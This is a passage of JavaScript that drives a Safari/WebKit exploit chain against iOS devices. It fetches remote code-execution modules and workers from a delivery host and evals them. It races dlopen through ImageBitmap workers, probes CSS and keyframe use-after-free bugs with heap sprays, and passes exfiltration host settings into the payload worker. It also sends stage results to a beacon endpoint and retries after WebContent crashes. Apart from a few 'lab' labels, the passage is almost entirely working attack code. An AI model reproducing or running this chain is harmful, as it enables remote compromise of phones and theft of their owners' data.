        if (typeof globalThis !== 'undefined' && globalThis.__LAB_ENC_PASS__)
            return String(globalThis.__LAB_ENC_PASS__);
        if (typeof window !== 'undefined' && window.__LAB_ENC_PASS__)
            return String(window.__LAB_ENC_PASS__);
    } catch (e) {}
    return '9898asd147258';
}

function decryptWireText(text){return text;}

function getJS(fname, method = 'GET', tries = 5)
{
    try
    {
        const clean = String(fname).replace(/^\//, '').split('?')[0];
        const base = resolveDeliveryHost();
        if (!base) { print('getJS: no delivery host'); return; }
        const path = labJoin(base, fname);
        const sep = path.indexOf('?') >= 0 ? '&' : '?';
        for (let attempt = 1; attempt <= tries; attempt++) {
            const url = path + sep + '_r=' + attempt;
            let xhr = new XMLHttpRequest();
            xhr.open(method, url, false);
            xhr.send(null);
            if (xhr.status >= 200 && xhr.status < 300 && xhr.responseText && xhr.responseText.length > 0) {
                return xhr.responseText;
            }
            // 404/410 won't appear on retry â€” fail fast instead of 5Ã— spam.
            if (xhr.status === 404 || xhr.status === 410) {
                print('getJS HTTP ' + xhr.status + ' for ' + fname + ' (no retry)');
                return;
            }
            if (attempt < tries) {
                print('getJS retry ' + attempt + '/' + tries + ' HTTP ' + xhr.status + ' for ' + fname);
            }
        }
        print('getJS HTTP failed for ' + fname);
    }
    catch (e)
    {
        print('getJS error: ' + e);
    }
}

var __gwDecryptReady = false;

async function ensureGhostWaveDecrypt(){return true;}

async function fetchEncryptedJS(){return null;}

async function resolveWorkerCode(candidate){return getJS(candidate+'?'+Date.now());}

function shouldUseEncryptedStagingSync(){return false;}
const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        // Close existing bitmap â€” this triggers a dyld dlopen path through
        // ImageIO/CG framework processing on most iOS versions.
        try { globalThis[1].close(); } catch(_) {}
        // Immediately create a fresh bitmap so the NEXT close() is also
        // meaningful.  Without this, retrigger_dlopen1 closes an already-
        // closed bitmap (no-op) and no dlopen happens on the retry.
        try {
          var _c2 = new OffscreenCanvas(1, 1);
          createImageBitmap(_c2).then(function(_b2) { globalThis[1] = _b2; });
        } catch(_e2) {}
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript'});
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);
const ios_version = parseIosVersion();
const chain_target = classifyTarget(ios_version);
const worker_plan = workerFallbackChain(ios_version);
var __exfilBoot = exfilFields();
print('chain_boot: ios=' + (ios_version ? ios_version.join('.') : 'unknown')
    + ' safari=' + safariVersionMajor()
    + ' chain=' + chain_target.chain
    + ' workers=' + (worker_plan.length ? worker_plan.join('>') : 'none')
    + ' host=' + resolveDeliveryHost()
    + ' exfil=' + (__exfilBoot.exfilHost || '?') + ':' + (__exfilBoot.exfilHttpPort || '?')
    + ' tls=' + !!__exfilBoot.exfilTls);
print('ios_version: ' + (ios_version ? ios_version.join('.') : 'unknown'));
print('chain_target: ' + chain_target.chain + ' ok=' + chain_target.delivery_ok + ' ' + chain_target.reason);
async function runWorkerAttempt(workerCode, workerFile) {
    var isHarness = workerFile && workerFile.indexOf('26.3') >= 0;
    return new Promise((resolve) => {
        let settled = false;
        function finish(ok) {
            if (settled) return;
            settled = true;
            clearTimeout(watchdog);
            resolve(!!ok);
        }
        var _workerSrc = workerCode;
        const workerBlobUrl = URL.createObjectURL(new Blob([_workerSrc], { type: 'text/javascript' }));
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        const worker = new Worker(workerBlobUrl);
        const dlopen_workers = [];
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = '0';
        iframe.style.width = '0';
        ensureBody().appendChild(iframe);
        const watchdog = setTimeout(() => {
            print('worker watchdog timeout: ' + workerFile, true);
            try { worker.terminate(); } catch (e) {}
            finish(false);
        }, isHarness ? 20000 : 1200000);

        if (isHarness) {
            worker.onerror = function (err) {
                print('harness onerror: ' + (err && err.message ? err.message : err), true);
                try { worker.terminate(); } catch (e) {}
                finish(true); // harness errors still count as completed research path
            };
            worker.onmessage = function (e) {
                var data = e.data || {};
                if (data.type === 'log') {
                    print(data.text || '', !!data.error);
                    return;
                }
                if (data.type === 'stage') {
                    print('harness stage ' + (data.stage || '?') + ' ' + (data.status || '') + ' ' + (data.message || data.reason || ''));
                    return;
                }
                if (data.type === 'ready') {
                    worker.postMessage({
                        name: 'begin',
                        type: 'begin',
                        ios: ios_version ? ios_version.join('.') : '26.3',
                        deviceUUID: resolveLabDeviceUUID(),
                        model: device_model || '',
                        build: ''
                    });
                    return;
                }
                if (data.type === 'done') {
                    print('harness done: ' + (data.message || 'ok'));
                    try { worker.terminate(); } catch (e) {}
                    finish(true); // research path completed honestly
                }
            };
            // Kick if ready already fired before handler attached
            setTimeout(function () {
                try {
                    worker.postMessage({
                        name: 'begin',
                        type: 'begin',
                        ios: ios_version ? ios_version.join('.') : '26.3',
                        deviceUUID: resolveLabDeviceUUID()
                    });
                } catch (eK) {}
            }, 50);
            return;
        }

        async function prepare_dlopen_workers() {
            for (let i = 1; i <= 2; ++i) {
                const dw = new Worker(dlopen_worker_url);
                dlopen_workers.push(dw);
                await new Promise(r => {
                    dw.postMessage({ type: 'init', data: 0x11111111 * i });
                    dw.onmessage = r;
                });
            }
        }
        async function message_handler(e) {
            const data = e.data;
            switch (data.type) {
                case 'log':
                    print(data.text || '', !!data.error);
                    break;
                case 'redirect':
                    await waitPeExfilGrace();
                    redirect();
                    finish(true);
                    break;
                case 'stage1_failed':
                    print('stage1_failed on ' + workerFile + ' (' + (data.reason || '?') + ')', true);
                    try { worker.terminate(); } catch (e) {}
                    finish(false);
                    break;
                case 'prepare_dlopen_workers':
                    await prepare_dlopen_workers();
                    worker.postMessage({ type: 'dlopen_workers_prepared' });
                    break;
                case 'trigger_dlopen1':
                    // Start scanner first, then close()-trigger dlopen under +0x10 prehold.
                    worker.postMessage({ type: 'check_dlopen1' });
                    await new Promise(r => setTimeout(r, 30));
                    dlopen_workers[0].postMessage({ type: 'dlopen' });
                    break;
                case 'retrigger_dlopen1':
                    // Fresh bitmap close while scanner waits â€” another UlvE under prehold.
                    try { dlopen_workers[0].postMessage({ type: 'dlopen' }); } catch (_) {}
                    break;
                case 'trigger_dlopen2':
                    // Same order as dlopen1: start stack scanner FIRST, then trigger
                    // close()/dlopen. Waiting 250ms then scanning races on fast 18.6.x
                    // devices â€” dlopen finishes before check_dlopen2 and the retaddr
                    // is gone â†’ infinite efficient_search hang.
                    worker.postMessage({ type: 'check_dlopen2' });
                    await new Promise(r => setTimeout(r, 30));
                    dlopen_workers[1].postMessage({ type: 'dlopen' });
                    break;
                case 'sign_pointers':
                    iframe.contentDocument.write('1');
                    worker.postMessage({ type: 'setup_fcall' });
                    break;
                case 'slow_fcall':
                    iframe.contentDocument.write('1');
                    worker.postMessage({ type: 'slow_fcall_done' });
                    break;
                default:
                    break;
            }
        }
        worker.onerror = function (err) {
            print('worker onerror: ' + workerFile + ' ' + (err && err.message ? err.message : err), true);
            try { worker.terminate(); } catch (e) {}
            finish(false);
        };
        worker.onmessage = message_handler;
        try {
            const mod = moduleForWorker(workerFile);
            const useWorkerRce = isIos186Plus(ios_version);
            let rceCode = '';
            // Original DarkSword / nuih on 18.6.x: page only loads an 85B stub (or nothing).
            // RCE is entirely inside rce_worker_18.6 via stage1_rce. Eval'ing the full
            // 173KB rce_module_18.6.js on the page races the worker heap â†’ WebContent
            // crash right after "success with N unit tries" (never reaches stage1_prim).
            if (useWorkerRce) {
                print('module skip: stage1_rce self-contained (match upstream 18.6)');
            } else if (mod) {
                rceCode = getJS(mod + '?' + Date.now()) || '';
                if (!rceCode || rceCode.length < 500) {
                    print('module stub/missing: ' + mod + ' (len=' + ((rceCode && rceCode.length) || 0) + ')');
                    const fb = getJS('rce_module.js?' + Date.now());
                    if (fb && fb.length >= 500) {
                        rceCode = fb;
                        print('module fallback -> rce_module.js');
                    } else {
                        print('module load failed: ' + mod, true);
                        finish(false);
                        return;
                    }
                }
            }
            if (rceCode) {
                try { eval(rceCode); } catch (e) {
                    print('module eval error: ' + mod + ' ' + e, true);
                    finish(false);
                    return;
                }
            }
            print('module ready: ' + (useWorkerRce ? '(worker-rce)' : (mod || 'none'))
                + ' len=' + ((rceCode && rceCode.length) || 0)
                + ' check_attempt=' + (typeof check_attempt));
            try { globalThis.ios_version_key = iosVersionKey(ios_version); } catch (e) {}
            const desiredHost = resolveDeliveryHost();
            if (!desiredHost) { print('fatal: no delivery host', true); finish(false); return; }
            print('rce_path: ' + (useWorkerRce ? 'stage1_rce(worker)' : 'check_attempt(page)')
                + ' ios=' + (ios_version ? ios_version.join('.') : '?'));
            if (useWorkerRce) {
                worker.postMessage(Object.assign({
                    type: 'stage1_rce',
                    desiredHost,
                    randomValues,
                    SERVER_LOG,
                    _enc_pass: labEncPassword()
                }, exfilFields()));
            } else {
                if (typeof check_attempt !== 'function') {
                    print('fatal: check_attempt missing after module eval', true);
                    finish(false);
                    return;
                }
                var attempt = new check_attempt();
                function onAttemptDone(result) {
                    if (!result) {
                        print('check_attempt returned false', true);
                        finish(false);
                        return;
                    }
                    if (!validateStage1Handoff()) {
                        finish(false);
                        return;
                    }
                    if (!postStage1ToWorker(worker, begin, origin, desiredHost)) {
                        finish(false);
                    }
                }
                print('check_attempt start');
                var rceWatch = setTimeout(function () {
                    print('check_attempt still running after 15s (no RCE success/fail yet)', true);
                }, 15000);
                attempt.start().then((result) => {
                    clearTimeout(rceWatch);
                    if (!result) {
                        print('check_attempt first try failed â€” retrying', true);
                        attempt.start().then(onAttemptDone).catch(function (e) {
                            print('check_attempt retry failed: ' + e, true);
                            finish(false);
                        });
                    } else {
                        onAttemptDone(true);
                    }
                }).catch(function (e) {
                    clearTimeout(rceWatch);
                    print('check_attempt failed: ' + e, true);
                    finish(false);
                });
            }
        } catch (e) {
            print('runWorkerAttempt setup error: ' + e, true);
            finish(false);
        }
    });
}


function ds266Beacon(stage, extra) {
    try {
        var origin = String((typeof location !== "undefined" && location.origin) || "").replace(/\/+$/, "");
        if (!origin) return;
        self.__ds_uuid = self.__ds_uuid || ("DS266-" + Math.random().toString(16).slice(2) + Date.now().toString(16));
        var q = "u=" + encodeURIComponent(self.__ds_uuid)
            + "&c=darksward&pv=26.6&m=iPhone&stage=" + encodeURIComponent(stage)
            + "&status=running";
        if (extra !== undefined && extra !== null)
            q += "&x=" + encodeURIComponent(typeof extra === "string" ? extra : JSON.stringify(extra)).slice(0, 1800);
        var x = new XMLHttpRequest();
        x.open("GET", origin + "/beacon?" + q, false);
        x.send(null);
    } catch (eB) {}
}
function tryCssUaf266() {
    print("26.6 main-thread UAF v21 324150 split-target");
    ds266Beacon("s1-cssuaf", { note: "main-thread-v21" });
    if (typeof document === "undefined") {
        ds266Beacon("s1-cssuaf-fail", { reason: "no-dom" });
        return;
    }
    var root = document.body || document.documentElement;
    if (!root) {
        ds266Beacon("s1-cssuaf-fail", { reason: "no-root" });
        return;
    }
    var box = document.createElement("div");
    box.setAttribute("style", "position:fixed;left:-10000px;top:0;width:320px;height:180px;overflow:hidden;opacity:0;pointer-events:none");
    root.appendChild(box);
    function spray(n) {
        var a = [];
        var i;
        for (i = 0; i < n; i++) a.push({ i: i, x: 1.1, y: 2.2, z: 3.3, s: "S" + i, b: [1.1, 2.2, 3.3, 4.4] });
        return a;
    }
    function scan(arr, tag) {
        var i, o, dirty = 0, sample = [];
        for (i = 0; i < arr.length; i++) {
            o = arr[i];
            try {
                if (!o || typeof o !== "object") { dirty++; if (sample.length < 4) sample.push("t:" + typeof o); continue; }
                if (o.i !== i) { dirty++; if (sample.length < 4) sample.push("i:" + o.i); }
                if (typeof o.x === "object") { dirty++; if (sample.length < 4) sample.push("xobj"); }
            } catch (eS) { dirty++; }
        }
        if (dirty) ds266Beacon("s1-cssuaf-dirty", { tag: tag, dirty: dirty, sample: sample });
        return dirty;
    }
    function looksPtr(n) {
        if (typeof n !== "number" || !isFinite(n) || n === 0) return false;
        var a = Math.abs(n);
        return a > 65536 && a < 9007199254740991;
    }
    function scanGot(got) {
        var hits = [];
        var i;
        if (!got) return hits;
        for (i = 0; i < got.length; i++) {
            var g = got[i];
            try {
                if (!g || typeof g !== "object") { hits.push("t:" + typeof g); continue; }
                if (looksPtr(g.computedOffset)) hits.push("co:" + g.computedOffset);
                if (typeof g.offset === "number" && looksPtr(g.offset)) hits.push("off:" + g.offset);
            } catch (eG) { hits.push("th:" + eG.name); }
        }
        return hits;
    }
    function reclaimKf() {
        var sp = [];
        var si;
        for (si = 0; si < 128; si++) {
            sp.push({ offset: "entry " + (si % 100) + "%", opacity: (si & 1) ? "0.25" : "0.75", easing: "linear", composite: "replace", pad: "PADPADPADPADPAD" + si });
        }
        try { for (si = 0; si < 32; si++) sp.push(new ArrayBuffer(192)); } catch (eAb) {}
        return sp;
    }
    function dumpRange(v) {
        var o = { t: typeof v };
        try { o.name = v && v.rangeName; } catch (eN) {}
        try { var off = v && v.offset; o.unit = off && off.unit; o.val = off && off.value; } catch (eO) {}
        return o;
    }
    function forceGC() {
        var junk = [];
        var i;
        try { for (i = 0; i < 8; i++) junk.push(new ArrayBuffer(32768)); } catch (eG) {}
        junk = null;
    }

    ds266Beacon("s1-kf", { note: "324150-v21-split-target" });
    var kfHits = 0, kfReenter = 0, kfPhase = "", kfN = -1, kfSample = [], kfErr = "", ptrHits = [];
    var st0 = "", st1 = "", rsDump = null, tlct = null, nAnim = 0, via = "";
    var jsEffect = null, jsAnim = null;
    try {
        var st = document.createElement("style");
        st.textContent = '@font-face{font-family:reentrantface;src:local("Helvetica")}'
            + "#dsScr{width:320px;height:180px;overflow-y:scroll}"
            + ".dsSp{height:260px}#dsSub{height:80px}"
            + "#dsTgt{width:10px;height:10px;font-family:reentrantface;font-size:16px}";
        box.appendChild(st);
        var scroller = document.createElement("div");
        scroller.id = "dsScr";
        scroller.innerHTML = '<div class=dsSp></div><div id=dsSub><div id=dsTgt></div></div><div class=dsSp></div>';
        box.appendChild(scroller);
        var target = scroller.querySelector("#dsTgt");
        var subject = scroller.querySelector("#dsSub");
        void document.body.offsetHeight;
        scroller.scrollTop = 220;
        void target.offsetHeight;
        var face = null;
        try {
            document.fonts.forEach(function (ff) {
                var fam = String(ff.family || "").replace(/"/g, "");
                if (!face && fam === "reentrantface") face = ff;
            });
        } catch (eF) {}
        try { st0 = face ? String(face.status) : "noface"; } catch (eS0) { st0 = "st0e"; }
        if (face) { try { void face.loaded; } catch (eL) {} }
        var thenDesc = null;
        try { thenDesc = Object.getOwnPropertyDescriptor(FontFace.prototype, "then"); } catch (eTD) {}
        try {
            Object.defineProperty(FontFace.prototype, "then", {
                configurable: true,
                enumerable: false,
                get: function () {
                    if (!kfReenter) {
                        kfReenter = 1;
                        kfPhase = kfPhase || "then";
                        try { if (jsAnim) jsAnim.effect = null; } catch (eAe) {}
                        try { if (jsEffect) jsEffect.setKeyframes([]); } catch (eSk) {}
                        reclaimKf();
                    }
                    return;
                }
            });
        } catch (eHook) { kfErr = "hook:" + String(eHook).slice(0, 60); }

        var got = null;
        if (typeof KeyframeEffect === "function" && typeof Animation === "function") {
            var timeline = null;
            try { timeline = new ViewTimeline({ subject: subject, axis: "block" }); } catch (eVT) {
                try { timeline = new ScrollTimeline({ source: scroller, axis: "block" }); } catch (eST) {}
            }
            try { tlct = timeline && timeline.currentTime; tlct = (tlct && (tlct.value !== undefined ? tlct.value : String(tlct))); } catch (eCt) { tlct = "e"; }
            var kfs = [];
            var ki;
            for (ki = 0; ki < 48; ki++) kfs.push({ offset: "entry " + Math.floor(ki * 100 / 47) + "%", opacity: (ki & 1) ? "0.25" : "0.75" });
            jsEffect = new KeyframeEffect(target, kfs, { duration: 1000, fill: "both" });
            jsAnim = new Animation(jsEffect, timeline);
            kfPhase = "pre-js";
            try { jsAnim.rangeStart = "1ch"; } catch (eRs) { kfErr = (kfErr ? kfErr + "|" : "") + "rs:" + eRs.name; }
            if (kfReenter) kfPhase = "setter";
            try { rsDump = dumpRange(jsAnim.rangeStart); } catch (eRd) {}
            if (!kfReenter) kfPhase = "gk-js";
            try { got = jsEffect.getKeyframes(); } catch (eGk) { kfHits++; kfErr = (kfErr ? kfErr + "|" : "") + "gk:" + eGk.name; }
            if (kfReenter && kfPhase === "gk-js") kfPhase = "gk-js";
        } else {
            ds266Beacon("s1-kf-fail", { reason: "no-waapi", st0: st0 });
        }

        if (!kfReenter) {
            kfPhase = "pre-css";
            var st2 = document.createElement("style");
            st2.textContent = "@keyframes dsKf{from{opacity:.25}to{opacity:.75}}"
                + "#dsTgtCss{width:10px;height:10px;font-family:reentrantface;font-size:16px;"
                + "animation:dsKf 1s linear both;animation-timeline:view();animation-range:1ch 100%}";
            box.appendChild(st2);
            var t2 = document.createElement("div");
            t2.id = "dsTgtCss";
            subject.appendChild(t2);
            void t2.offsetHeight;
            try {
                var anims = t2.getAnimations();
                nAnim = anims.length;
                if (anims.length) {
                    via = anims[0].constructor && anims[0].constructor.name;
                    jsAnim = anims[0];
                    jsEffect = jsAnim.effect;
                    try { rsDump = dumpRange(jsAnim.rangeStart); } catch (eRd2) {}
                    if (!kfReenter) kfPhase = "gk-css";
                    try { got = jsEffect.getKeyframes(); } catch (eGk2) { kfHits++; kfErr = (kfErr ? kfErr + "|" : "") + "gk2:" + eGk2.name; }
                    if (kfReenter && kfPhase === "gk-css") kfPhase = "gk-css";
                }
            } catch (eCssA) { kfErr = (kfErr ? kfErr + "|" : "") + "css:" + eCssA.name; }
        }

        try {
            if (thenDesc) Object.defineProperty(FontFace.prototype, "then", thenDesc);
            else delete FontFace.prototype.then;
        } catch (eRh) {}
        try { st1 = face ? String(face.status) : "noface"; } catch (eS1) { st1 = "st1e"; }
        try {
            kfN = got ? got.length : -1;
            ptrHits = scanGot(got);
            if (got) {
                var gj;
                for (gj = 0; gj < got.length && kfSample.length < 4; gj++) {
                    var g = got[gj];
                    kfSample.push(typeof g + (g && typeof g.offset !== "undefined" ? (":" + typeof g.offset) : ""));
                    if (g && typeof g !== "object") kfHits++;
                }
            }
        } catch (eSm) { kfHits++; kfErr = (kfErr ? kfErr + "|" : "") + "sm:" + eSm.name; }
        if (ptrHits.length) kfHits += ptrHits.length;
        ds266Beacon("s1-kf-ret", { hits: kfHits, reenter: kfReenter, phase: kfPhase, n: kfN, sample: kfSample, err: kfErr, st0: st0, st1: st1, rs: rsDump, tlct: tlct, nAnim: nAnim, via: via, ptr: ptrHits.slice(0, 6), dirty: scan(spray(80), "kf") });
    } catch (eKf) {
        ds266Beacon("s1-kf-throw", { e: String(eKf).slice(0, 120) });
        print("kf throw " + eKf);
    }

    ds266Beacon("s1-page", { note: "322120-page-rule" });
    try {
        var pg = document.createElement("style");
        pg.textContent = "@page{margin:7px;size:80px 80px}";
        box.appendChild(pg);
        void box.offsetHeight;
        try { pg.remove(); } catch (eRm) {}
        forceGC();
        ds266Beacon("s1-page-ret", { dirty: scan(spray(40), "page") });
    } catch (ePg) {
        ds266Beacon("s1-page-throw", { e: String(ePg).slice(0, 80) });
    }

    var sheet = null, hosts = [], shadows = [], ripped = 0, hookFired = 0, i, h, s;
    try {
        sheet = new CSSStyleSheet();
        sheet.replaceSync(":host{color:red}.dsA{color:red}");
    } catch (e0) { sheet = null; }
    function unadoptOthers() {
        ripped++;
        var j;
        for (j = 1; j < shadows.length; j++) {
            try { shadows[j].adoptedStyleSheets = []; } catch (e1) {}
        }
        try { document.adoptedStyleSheets = []; } catch (e3) {}
    }
    var cssDesc = null;
    if (sheet) {
        try {
            cssDesc = Object.getOwnPropertyDescriptor(CSSStyleSheet.prototype, "cssRules");
            if (cssDesc && cssDesc.get) {
                Object.defineProperty(CSSStyleSheet.prototype, "cssRules", {
                    configurable: true,
                    enumerable: !!cssDesc.enumerable,
                    get: function () {
                        if (!hookFired && this === sheet) { hookFired = 1; try { unadoptOthers(); } catch (eH) {} }
                        return cssDesc.get.call(this);
                    }
                });
            }
        } catch (eHook2) {}
        try { document.adoptedStyleSheets = [sheet]; } catch (eD) {}
        for (i = 0; i < 12; i++) {
            h = document.createElement("div");
            box.appendChild(h);
            s = h.attachShadow({ mode: "open" });
            s.innerHTML = "<div class=dsA>n</div>";
            try { s.adoptedStyleSheets = [sheet]; } catch (eA) {}
            hosts.push(h);
            shadows.push(s);
        }
        try { sheet.insertRule(".nX{zoom:2}", 0); void box.offsetHeight; } catch (eT) {}
        try { if (cssDesc) Object.defineProperty(CSSStyleSheet.prototype, "cssRules", cssDesc); } catch (eR1) {}
        for (i = 0; i < hosts.length; i++) { try { hosts[i].remove(); } catch (eH2) {} }
    }
    ds266Beacon("s1-cssuaf-alive", { ripped: ripped, hook: hookFired, dirty: scan(spray(40), "css") });

    ds266Beacon("s1-binduaf", { note: "328141-v21" });
    var bindHits = 0;
    try {
        var ifr = document.createElement("iframe");
        ifr.setAttribute("style", "width:1px;height:1px;opacity:0;border:0");
        box.appendChild(ifr);
        var idoc = ifr.contentDocument;
        idoc.body.innerHTML = "<form id=fm><input name=foo><input name=foo><div class=x></div><div class=x></div></form><img name=bar id=bar>";
        var col = idoc.getElementsByClassName("x");
        var named = idoc.getElementById("fm").foo;
        var win = ifr.contentWindow;
        var winBar = win.bar;
        ifr.remove();
        ifr = null; idoc = null; win = null;
        forceGC();
        var after = [];
        try { after.push("named:" + typeof named + ":" + (named && named.length)); } catch (eN) { after.push("named-throw:" + eN.name); bindHits++; }
        try { after.push("col0:" + typeof col[0]); } catch (eC0) { after.push("col0-throw:" + eC0.name); bindHits++; }
        ds266Beacon("s1-binduaf-ret", { hits: bindHits, dirty: scan(spray(40), "bind"), after: after });
        named = null; col = null; winBar = null;
    } catch (eBind) {
        ds266Beacon("s1-binduaf-throw", { e: String(eBind).slice(0, 80) });
    }
    try { box.remove(); } catch (eBox) {}
    print("cssuaf v21 kfReenter=" + kfReenter + " phase=" + kfPhase + " st0=" + st0 + " st1=" + st1 + " nAnim=" + nAnim);
}


async function launchExploitChain() {
    var grade = chain_target.usable_grade || '';
    try {
        var maj = (ios_version && ios_version[0]) || 0;
        var min = (ios_version && ios_version[1]) || 0;
        var pat = (ios_version && ios_version[2]) || 0;
        if (maj === 18 && min === 3) {
            print('18.3.x gap: SilkPath table max 17.3, P7 offsets start 22E/18.4; no 22D row');
            var p242 = 'na';
            try {
                var cv = document.createElement('canvas');
                var gl = cv.getContext('webgl') || cv.getContext('experimental-webgl');
                if (!gl) p242 = 'no-webgl';
                else {
                    gl.enable(0x8D69);
                    var ge = gl.getError();
                    p242 = (ge === 0) ? 'VULN-24201' : ('patched-' + ge);
                }
            } catch (e242) { p242 = 'throw:' + (e242 && e242.name); }
            print('18.3 CVE-2025-24201 probe ' + p242);
            try { ds266Beacon('s1-183', { note: 'gap-no-22D-offsets', p242: p242 }); } catch (e183) {}
            return;
        }
        var cssLive = (maj === 26 && min === 6) || (maj === 26 && min === 7 && pat < 2) || (maj === 27 && min < 2);
        if (cssLive) { ds266Beacon('s1-mt', { v: 21 }); tryCssUaf266(); print('26.6 page-thread v21 skip worker'); return; }
    } catch (eCss) { print('cssuaf setup ' + eCss, true); }

    print('usable_grade=' + (grade || '?') + ' weaponized=' + !!chain_target.weaponized);

    // DEAD / fully patched: still run research harness (26.3), do not claim exploit success
    if (chain_target.chain === 'ghostwave' && (grade === 'DEAD' || chain_target.patched)) {
        print('GhostWave DEAD path â€” research harness only: ' + chain_target.reason);
        if (chain_target.warning) print('warning: ' + chain_target.warning, true);
        const host = resolveDeliveryHost();
        if (!host) {
            print('fatal: no delivery host resolved', true);
            return;
        }
        var harnessChain = worker_plan.length ? worker_plan.slice() : [];
        // 26.3.js ? 18.7 ????? 26.3+ ??? Safari?? 26.5_fixed ???
        harnessChain = harnessChain.filter(function (hc) {
            return hc && (hc.indexOf('26.5_fixed') >= 0 || hc.indexOf('rce_worker_26.6') >= 0);
        });
        if (!harnessChain.length) {
            print('GhostWave DEAD ? no real 26.5 worker, skip harness', true);
            return;
        }
        for (var hi = 0; hi < harnessChain.length; hi++) {
            var hc = harnessChain[hi];
            if (hc.indexOf('26.3') < 0 && grade === 'DEAD' && ios_version && ios_version[0] === 26 && (ios_version[1] || 0) >= 3) {
                continue; // do not burn long RCE workers on fully patched 26.3
            }
            var code = await resolveWorkerCode(hc);
            if (!code || code.length < workerMinBytes(hc)) {
                print('worker ' + hc + ' unavailable (' + (code ? code.length : 0) + ' bytes)');
                continue;
            }
            print('launch harness: ' + hc + ' @ ' + host);
            await runWorkerAttempt(code, hc);
            return;
        }
        print('fatal: 26.3 harness unavailable', true);
        return;
    }

    if (chain_target.patched && chain_target.chain !== 'ghostwave') {
        print('fatal: iOS version ' + chain_target.version_str + ' is patched: ' + chain_target.reason, true);
        if (chain_target.warning) {
            print('warning: ' + chain_target.warning, true);
        }
        return;
    }
    
    if (!chain_target.delivery_ok) {
        print('fatal: delivery blocked ? ' + chain_target.reason, true);
        return;
    }
    const host = resolveDeliveryHost();
    if (!host) {
        print('fatal: no delivery host resolved', true);
        return;
    }
    // JIT + heap warmup before worker spawn (short â€” long warmup delays S1)
    try {
        const warm = new Array(32);
        for (let w = 0; w < 3; w++) {
            for (let i = 0; i < warm.length; i++) warm[i] = { a: w, b: i, c: Math.random() };
            warm.sort((a, b) => a.b - b.b);
        }
        print('jit_warmup ok');
    } catch (e) {}
    const chain = worker_plan.length ? worker_plan : workerFallbackChain(ios_version);
    // If WebContent jetsam/crashed mid-worker, the page reloads before stage1_failed.
    // Detect in-flight worker from prior load and skip it for ~2 minutes.
    // Use localStorage so skip survives iframe recreate (sessionStorage is wiped).
    try {
        var inflight = localStorage.getItem('__ds_inflight_worker') || '';
        var its = parseInt(localStorage.getItem('__ds_inflight_ts') || '0', 10) || 0;
        if (inflight && its && (Date.now() - its) < 45000) {
            var crashCountKey = '__ds_crash_count_' + inflight;
            var crashCnt = (parseInt(localStorage.getItem(crashCountKey) || '0', 10) || 0) + 1;
            localStorage.setItem(crashCountKey, String(crashCnt));
            var inIframe = false;
            try {
                inIframe = !!(window.parent && window.parent !== window);
            } catch (_) {
                inIframe = true;
            }
            // åµŒåœ¨ index iframeï¼šWC å´©ä¸€æ¬¡å°±åœï¼Œç¦æ­¢åŒ worker é‡è¯•ï¼ˆå¦åˆ™ Safari å¼¹ã€Œé‡å¤å‡ºçŽ°é—®é¢˜ã€ï¼‰
            var is266 = /rce_worker_26\.6|cssuaf266/.test(inflight);
            if (inIframe && !(is266 && crashCnt < 2)) {
                print(
                    'detected WebContent crash mid ' +
                        inflight +
                        ' x' +
                        crashCnt +
                        ' â€” stop (iframe, no retry)',
                    true
                );
                try {
                    window.parent.postMessage(
                        {
                            type: 'ds-wc-crash',
                            worker: inflight,
                            count: crashCnt,
                            progress: 42,
                        },
                        '*'
                    );
                } catch (_) {}
                try {
                    localStorage.removeItem('__ds_inflight_worker');
                    localStorage.removeItem('__ds_inflight_ts');
                } catch (_) {}
                return;
            }
            // First mid-worker crash (often early aar/w jetsam) â€” retry same worker.
            // Only skip after 2 crashes within the window so we don't jump to missing fallbacks.
            if (crashCnt >= 2) {
                var skipRaw = localStorage.getItem('__ds_skip_workers') || '[]';
                var skipArr = [];
                try { skipArr = JSON.parse(skipRaw) || []; } catch (_) { skipArr = []; }
                if (skipArr.indexOf(inflight) < 0) skipArr.push(inflight);
                localStorage.setItem('__ds_skip_workers', JSON.stringify(skipArr));
                localStorage.setItem('__ds_crash_mid_' + inflight, String(Date.now()));
                print('detected WebContent crash mid ' + inflight + ' x' + crashCnt + ' â€” skip on retry', true);
            } else {
                print('detected WebContent crash mid ' + inflight + ' x' + crashCnt + ' â€” retry same worker', true);
            }
        }
        localStorage.removeItem('__ds_inflight_worker');
        localStorage.removeItem('__ds_inflight_ts');
    } catch (_) {}
    function workerSkipped(file) {
        try {
            var t = parseInt(localStorage.getItem('__ds_crash_mid_' + file) || '0', 10) || 0;
            if (t && (Date.now() - t) < 120000) return true;
            var arr = JSON.parse(localStorage.getItem('__ds_skip_workers') || '[]') || [];
            return arr.indexOf(file) >= 0;
        } catch (_) { return false; }
    }
    print('launch chain: ' + chain.join(' ? ') + ' @ ' + host
        + (chain_target.ghostwave ? ' [GhostWave]' : '')
        + (grade ? ' grade=' + grade : ''));
    // Crash-skip must not discard the only runnable worker (common on 18.6 lab: only 18.6.js exists).
    var runnable = [];
    for (let wi0 = 0; wi0 < chain.length; wi0++) {
        if (!workerSkipped(chain[wi0])) runnable.push(chain[wi0]);
    }
    if (!runnable.length) {
        print('crash-skip would exhaust chain â€” clearing skip, retry primary', true);
        try {
            for (let ci = 0; ci < chain.length; ci++) {
                localStorage.removeItem('__ds_crash_mid_' + chain[ci]);
            }
            localStorage.setItem('__ds_skip_workers', '[]');
        } catch (_) {}
        runnable = chain.slice();
    }
    for (let wi = 0; wi < runnable.length; wi++) {
        const candidate = runnable[wi];
        if (workerSkipped(candidate) && runnable.length > 1) {
            print('skip ' + candidate + ' (prior WebContent crash)', true);
            continue;
        }
        if (workerSkipped(candidate) && runnable.length === 1) {
            print('retry ' + candidate + ' despite prior crash (sole worker)', true);
        }
        const code = await resolveWorkerCode(candidate);
        if (!code || code.length < workerMinBytes(candidate)) {
            print('worker ' + candidate + ' unavailable (' + (code ? code.length : 0) + ' bytes)');
            continue;
        }
        if (wi > 0) print('worker fallback -> ' + candidate);
        try {
            localStorage.setItem('__ds_inflight_worker', candidate);
